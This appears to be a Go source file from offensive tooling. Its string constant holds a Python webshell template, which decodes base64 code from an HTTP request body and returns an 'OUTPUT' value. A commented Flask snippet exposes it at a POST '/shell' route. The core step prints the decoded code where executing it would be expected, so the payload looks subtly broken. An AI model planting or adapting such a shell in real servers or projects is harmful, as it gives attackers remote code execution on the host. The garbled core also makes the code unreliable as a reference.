package payload
const pyRawShell = `#!/usr/bin/env python3
# Python webshell (raw mode)
import base64

def handle_request(get_input_stream, response_writer=None):
    body = get_input_stream().read()
    code = base64.b64decode(body).decode('utf-8')
    g = {'__builtins__': __builtins__}
    print(code, g)
    if response_writer and 'OUTPUT' in g:
        response_writer(g['OUTPUT'])

# Flask 示例：
# @app.route('/shell', methods=['POST'])
# def shell():
#     handle_request(lambda: request.stream, lambda out: Response(out, mimetype='text/plain'))
`

